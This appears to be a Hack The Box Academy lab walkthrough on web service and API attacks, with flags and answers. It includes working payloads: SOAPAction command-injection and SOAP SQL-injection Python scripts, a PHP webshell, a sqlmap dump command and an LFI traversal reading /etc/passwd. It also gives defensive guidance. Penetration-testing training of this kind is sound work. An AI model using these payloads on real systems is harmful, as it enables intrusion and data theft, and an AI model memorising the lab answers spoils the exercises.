---
title: "HTB Labs: Part 39 - Web Service & API Attacks - Full Solutions"
date: 2026-06-22 19:00:00 +0200
categories: [Hack The Box, HTB Academy]
tags: [hackthebox, htb-academy, api-attacks, cpts, wsdl, soap-injection, rest-api, idor, xml-attacks, flags]
description: "Auditing web services and enterprise APIs: WSDL service mapping, SOAPAction header tampering, XML injection, REST API authentication bypasses, and IDOR."
image:
  path: /assets/images/posts/htb-academy/web-service-and-api-attacks-cover.png
  alt: "HTB Labs: Part 39 - Web Service & API Attacks - Full Solutions"
series: "HTB Labs"
part: 39
toc: true
schema:
  type: Article
  author: Abdulrahman M. Fathi
mermaid: true
---

Welcome to **Part 39** of our hands-on walkthrough series covering the **Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS)** track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into **Web Service & API Attacks** (Tier II • Medium • Offensive). We break down the underlying mechanics of SOAP web services, REST APIs, WSDL enumeration, XML signature wrapping, XXE injection in web services, command injection, and API authorization flaws, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |
| :--- | :--- |
| **Module Name** | `Web Service & API Attacks` |
| **Official HTB Academy Track** | [https://academy.hackthebox.com/module/161](https://academy.hackthebox.com/module/161) |
| **Curriculum Tier & Difficulty** | `Tier II` • `Medium` |
| **Certification Pathway** | `HTB Certified Penetration Testing Specialist (CPTS)` (Part 39 of 41) |
| **Author & Technical Attribution** | `Abdulrahman M. Fathi (0x3bdo)` |
| **Content Focus** | `Hands-on Walkthrough & Remediation` |

## Key Technical Takeaways

* **WSDL Discovery & Analysis**: Discovers and parses Web Services Description Language (WSDL) files to map all exposed operations and parameters.
* **SOAP Message Manipulation**: Crafts and tampers with XML-based SOAP envelopes to bypass business logic and authentication controls.
* **XML Injection & XXE**: Injects malicious entity definitions into XML payloads to achieve file disclosure and internal SSRF.
* **API Command & SQL Injection**: Tests REST and SOAP endpoints for underlying command and database injection vulnerabilities.
* **Modern Defensive Controls**: Deploys API gateways, schema validators, and disallows external DTD processing across web services.

## Executive Summary & Assessment Scope

Web services and enterprise APIs facilitate machine-to-machine communication using standardized XML (SOAP) or JSON (REST) protocols. When these services fail to validate XML schemas or implement robust authorization, they become susceptible to severe injection and data disclosure attacks.

In this module, we conduct an exhaustive study of web service and API attacks. We parse WSDL files, manipulate SOAP envelopes, exploit XML External Entity flaws, execute arbitrary commands, and extract all module flags.

---

## Hands-on Lab Walkthrough & Methodology


### Web Service & API Attacks

> **Lab Question (Page 1)**: If you should think of the operation object in WSDL as a programming concept, which of the following is closer in terms of the provided functionality? Answer options (without quotation marks): "Data Structure", "Method", "Class"
>
> **Flag / Answer**: `Method`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

'WSDL stands for Web Service Description Language. WSDL is an XML-based
file exposed by web services that informs clients of the provided services/methods, including
where they reside and the method-calling convention.'
GPT explanation:

![Figure 1.1 — Lab execution and output verification (Page 1)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p001_01.png)
*Figure 1.1 — Lab execution and output verification (Page 1)*


### SOAPAction Spoofing

> **Lab Question (Page 2)**: Exploit the SOAPAction spoofing vulnerability and submit the architecture of the web server as your answer . Answer options (without quotation marks): "x86_64", "x86"
>
> **Flag / Answer**: `x86_64`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

we will use the following python script:

```python
import requests

payload = '''<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:tns="http://tempuri.org/" xmlns:tm="http://microsoft.com/wsdl/mime/textMatching/">
<soap:Body>
<LoginRequest xmlns="http://tempuri.org/">
<cmd>uname -m</cmd>
</LoginRequest>
</soap:Body>
</soap:Envelope>'''

print(requests.post("http://<TARGET-IP>:3002/wsdl", data=payload, headers={"SOAPAction":'"ExecuteCommand"'}).content)
```

saved in the pwnbox as `script.py`. The marked part is the command being run – `uname -m` – the command used to determine the machine's architecture:

We can see the architecture in the 'result' tag.

![Figure 2.1 — Lab execution and output verification (Page 2)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p002_01.jpg)
*Figure 2.1 — Lab execution and output verification (Page 2)*

![Figure 2.2 — Lab execution and output verification (Page 2)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p002_02.jpg)
*Figure 2.2 — Lab execution and output verification (Page 2)*


### Information Disclosure (with a twist of SQLi)

> **Lab Question (Page 3)**: Exploit the command injection vulnerability of the target to execute an "id" command. Submit the privileges under which the server is running as your answer. Answer options (without quotation marks): "user", "www-data", "root"
>
> **Flag / Answer**: `root`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

we run the command:
```bash
curl http://<target-IP>:3003/ping-server.php/system/ls
```


> **Lab Question**: To execute commands featuring arguments via http://<TARGET IP>:3003/ping-server.php/system/{cmd} you may have to use ______. Answer options (without quotation marks): "Encryption", "Hashing", "URL Encoding"
>
> **Flag / Answer**: `URL Encoding`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

As the command injection is done on a web service, URL encoding
might be necessary.

API Attacks
Information Disclosure (with a twist of SQLi):
> **Lab Question**: What is the username of the third user (id=3)?
>
> **Flag / Answer**: `WebServices`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

We run the command:
```bash
curl http://<target-IP>:3003/?id=3
```

![Figure 3.1 — Lab execution and output verification (Page 3)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p003_01.jpg)
*Figure 3.1 — Lab execution and output verification (Page 3)*

![Figure 3.2 — Lab execution and output verification (Page 3)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p003_02.jpg)
*Figure 3.2 — Lab execution and output verification (Page 3)*


> **Lab Question (Page 4)**: Identify the username of the user that has a position of 736373 through SQLi. Submit it as your answer.
>
> **Flag / Answer**: `HTB{THE_FL4G_FOR_SQLI_IS_H3RE}`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

we will use sqlmap:
```bash
sqlmap http://<target-IP>:3003/?id=1 --batch --dump -v 0
```
('-batch' is to automatically answer prompts with default answers, '-dump' is to
dump the databases, '-v 0' is to suppress noise in the output)

*
*

![Figure 4.1 — Lab execution and output verification (Page 4)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p004_01.png)
*Figure 4.1 — Lab execution and output verification (Page 4)*

![Figure 4.2 — Lab execution and output verification (Page 4)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p004_02.jpg)
*Figure 4.2 — Lab execution and output verification (Page 4)*


### Arbitrary File Upload

> **Lab Question (Page 5)**: Achieve remote code execution and submit the server's hostname as your answer.
>
> **Flag / Answer**: `nix01-websvc`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

we now to go port 3001 of the target machine:
`http://<target-IP>:3001/`


We will upload the webshell
<?php if(isset($_REQUEST['cmd'])){ $cmd =
($_REQUEST['cmd']); system($cmd); die; }?>


Using anonymous upload.

Upon upload – we are directed to this page:

![Figure 5.1 — Lab execution and output verification (Page 5)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p005_01.jpg)
*Figure 5.1 — Lab execution and output verification (Page 5)*

![Figure 5.2 — Lab execution and output verification (Page 5)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p005_02.jpg)
*Figure 5.2 — Lab execution and output verification (Page 5)*


> **Lab Question (Page 6)**: Through the LFI vulnerability identify an existing user on the server whose name starts with "ub". Answer format: ub****
>
> **Flag / Answer**: `ubuntu`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

we now check port 3000 of the target machine:
```bash
curl http://<target-IP>:3000/api
```


It's up.

Let's run API endpoint brute force using the wordlist 'common-api-endpoints-
mazen160.txt' – downloaded manually to the pwnbox, and the tool ffuf:
```bash
ffuf -w "common-api-endpoints-mazen160.txt" -u
'http://`<target-IP>`:3000/api/FUZZ' -s
```

![Figure 6.1 — Lab execution and output verification (Page 6)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p006_01.jpg)
*Figure 6.1 — Lab execution and output verification (Page 6)*

![Figure 6.2 — Lab execution and output verification (Page 6)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p006_02.jpg)
*Figure 6.2 — Lab execution and output verification (Page 6)*

![Figure 6.3 — Lab execution and output verification (Page 6)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p006_03.jpg)
*Figure 6.3 — Lab execution and output verification (Page 6)*


There is the API endpoint /api/download.

Inspecting it with 'curl':
```bash
curl http://<target-IP>:3000/api/download
```


We need a file name.

We will use LFI to get the content of the users, from '/etc/passwd', and filtering
for 'ub':

```bash
curl http://10.129.152.166:3000/api/download/..%2f..%2f..%2f..%2f etc%2fpasswd | grep ub
```

![Figure 7.1 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p007_01.jpg)
*Figure 7.1 — Lab execution and output verification (Page 7)*

![Figure 7.2 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p007_02.jpg)
*Figure 7.2 — Lab execution and output verification (Page 7)*

![Figure 7.3 — Lab execution and output verification (Page 7)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p007_03.jpg)
*Figure 7.3 — Lab execution and output verification (Page 7)*


### Cross-Site Scripting (XSS)

> **Lab Question (Page 8)**: If we URL-encoded our payload twice, would it still work? Answer format: Yes, No
>
> **Flag / Answer**: `No`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

We will use burpsuite encoder to URL encode the already once-
encoded payload:


Now let's test it:

No alert were prompted.

Server-Side Request Forgery (SSRF):
> **Lab Question**: Can you leverage the SSRF vulnerability to identify port 3002 listening locally on the web server? Answer format: Yes, No
>
> **Flag / Answer**: `Yes`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

SSRF allows the attacker to forge requests in behalf of the server,
including a command to check localhost running services in the server .

![Figure 8.1 — Lab execution and output verification (Page 8)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p008_01.png)
*Figure 8.1 — Lab execution and output verification (Page 8)*

![Figure 8.2 — Lab execution and output verification (Page 8)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p008_02.jpg)
*Figure 8.2 — Lab execution and output verification (Page 8)*


### Capstone: Skills Assessment

> **Lab Question (Page 9)**: There are more than one payload lengths to exploit/trigger the ReDoS vulnerability. Answer format: Yes, No
>
> **Flag / Answer**: `Yes`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

XML External Entity (XXE) Injection:
> **Lab Question**: What URI scheme should you specify inside an entity to retrieve the content of an internal file? Answer options (without quotation marks): "http", "https", "data", "file"
>
> **Flag / Answer**: `file`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

'We have called our external entity somename, and it will use the SYSTEM
keyword, which must have the value of a URL, or we can try using a URI scheme/protocol
such as file:// to call internal files.'

Web Service & API Attacks - Skills Assessment:
> **Lab Question**: Submit the password of the user that has a username of "admin". Answer format: FLAG{string}. Please note that the service will respond successfully only after submitting the proper SQLi payload, otherwise it will hang or throw an error .
>
> **Flag / Answer**: `FLAG{1337_SQL_INJECTION_IS_FUN_:)}`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

We will start by entering:
`http://<target-IP>:3001`


We get a login form.

Let's intercept the login request with burpsuite:

We can observe that the parameters are sent via XML.

The parameters can be susceptible to SQL injection, however we will not
trigger it regularly, but using SOAP (Simple Object Access Protocol)

we send SOAP (Simple Object Access Protocol) to the server WSDL page:
`http://<target-IP>:3002/wsdl`

![Figure 10.1 — Lab execution and output verification (Page 10)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p010_01.jpg)
*Figure 10.1 — Lab execution and output verification (Page 10)*

![Figure 10.2 — Lab execution and output verification (Page 10)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p010_02.png)
*Figure 10.2 — Lab execution and output verification (Page 10)*


first – some explanation about the SOAP and WSDL:


The WSDL can be found in
`http://10.129.202.133:3002/wsdl?wsdl`


*
*


The entire page will not be displayed due to length, but the relevant part is
marked – the parameters: username and password.

![Figure 11.1 — Lab execution and output verification (Page 11)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p011_01.png)
*Figure 11.1 — Lab execution and output verification (Page 11)*

![Figure 11.2 — Lab execution and output verification (Page 11)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p011_02.jpg)
*Figure 11.2 — Lab execution and output verification (Page 11)*

![Figure 11.3 — Lab execution and output verification (Page 11)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p011_03.jpg)
*Figure 11.3 — Lab execution and output verification (Page 11)*


Now – we will develop the SOAP request to the WSDL page, in the 'user'
parameter – we will make sure to include SQL injection of the format:
admin' or '1'='1
* more of SQL injection was covered in 'SQL Injection Fundamentals' module
→  'Subverting Query Logic' section (page 7). *:
```python
import requests

# Crafting the SOAP payload with SQL injection in the username parameter
payload = '''<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:tns="http://tempuri.org/" xmlns:tm="http://microsoft.com/wsdl/mime/textMatching/">
<soap:Body>
<LoginRequest xmlns="http://tempuri.org/">
<username>admin' or '1'='1</username>
<password>admin</password>
</LoginRequest>
</soap:Body>
</soap:Envelope>'''

# Sending the SOAP request to the target
response = requests.post(
    "http://<target-IP>:3002/wsdl",  # SOAP endpoint
    data=payload,
    headers={
        "SOAPAction": '"Login"',  # Specifying the Login SOAP action
        "Content-Type": "text/xml; charset=utf-8"
    }
)

# Printing the server's response
print(response.content)
```

*make sure to replace `<target-IP>` in the script to the target IP.*


We will save the script as 'SOAP .py':

*in red – the SQL Injection payload. in cyan – the target server IP*.

Let's run it:

![Figure 13.1 — Lab execution and output verification (Page 13)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p013_01.jpg)
*Figure 13.1 — Lab execution and output verification (Page 13)*

![Figure 13.2 — Lab execution and output verification (Page 13)](/assets/images/posts/htb-academy/web-service-and-api-attacks/p013_02.jpg)
*Figure 13.2 — Lab execution and output verification (Page 13)*


---

## Enterprise Defense & Mitigation Blueprint

To neutralize the attack vectors demonstrated throughout this module, security engineers and infrastructure administrators should implement layered defense-in-depth controls:

1. **Principle of Least Privilege (PoLP)**: Strictly segregate administrative rights, isolate service accounts into managed domains (gMSAs), and strip unnecessary capabilities (`CAP_SETUID`, `SeImpersonatePrivilege`).
2. **Input Validation & Parameterization**: Neutralize command injection, LFI, and parameter tampering at the source by utilizing strict type allowlists, parameterized ORMs, and secure input sanitization.
3. **Network Boundary Segmentation**: Isolate sensitive internal management ports (SSH, WinRM, SMB, RDP, SQL) behind bastion hosts and multi-factor VPN gateways with network-level microsegmentation.
4. **Telemetry & Threat Detection**: Forward audit logs (Sysmon, Windows Event Logs, Linux Auditd, Zeek) to a centralized SIEM with behavioral rules targeting anomalous process spawning (`cmd.exe` from `w3wp.exe`, unexpected SUID execution, or mass port probing).


---

## MITRE ATT&CK Mapping & Threat Matrix

| Security Domain | Mapping Specification |
| :--- | :--- |
| **Primary Tactic** | Enterprise Penetration Testing & Adversary Simulation |
| **Mitre Techniques** | `T1190, T1059` |
| **Common Weakness Enumerations** | `CWE-611, CWE-918, CWE-89` |

### Adversary Tradecraft & Technique Breakdown

| Technique ID | Technique Name | Tactic | Applied Offensive / Defensive Context |
| :--- | :--- | :--- | :--- |
| [`T1190`](https://attack.mitre.org/techniques/T1190/) | **Exploit Public-Facing Application** | `Initial Access` | Targeting SOAP XML and REST endpoints with injection and deserialization |
| [`T1059`](https://attack.mitre.org/techniques/T1059/) | **Command and Scripting Interpreter** | `Execution` | Achieving remote command execution through API payload handling |


### Identified Common Weakness Enumerations (CWE)

- [`CWE-611`: Improper Restriction of XML External Entity Reference (XXE)](https://cwe.mitre.org/data/definitions/611.html)
- [`CWE-918`: Server-Side Request Forgery (SSRF)](https://cwe.mitre.org/data/definitions/918.html)
- [`CWE-89`: SQL Injection in Web Services](https://cwe.mitre.org/data/definitions/89.html)


---

## Detection Engineering & Defensive Countermeasures

Modern enterprise security programs must implement proactive, layered defense-in-depth controls to detect and mitigate the techniques covered in this module:

- Disable XML external entity parsing across all SOAP web service endpoints and XML parsers.
- Deploy API gateways (Kong, Apigee) that enforce strict JSON/XML schema validation before routing requests to backend services.
- Implement mutual TLS (mTLS) for internal microservice-to-microservice API communication.


---

## Authoritative References & Recommended Reading

- [HTB Academy: Web Service & API Attacks](https://academy.hackthebox.com/module/161) — *Official Hack The Box curriculum track*
- [OWASP API Security Top 10 2023](https://owasp.org/API-Security/) — *Official standard for API vulnerabilities*
- [W3C SOAP 1.2 Specification](https://www.w3.org/TR/soap12-part1/) — *Official SOAP messaging framework specification*
- [PortSwigger: Web Service Vulnerabilities](https://portswigger.net/web-security/api-testing) — *Interactive testing guides*

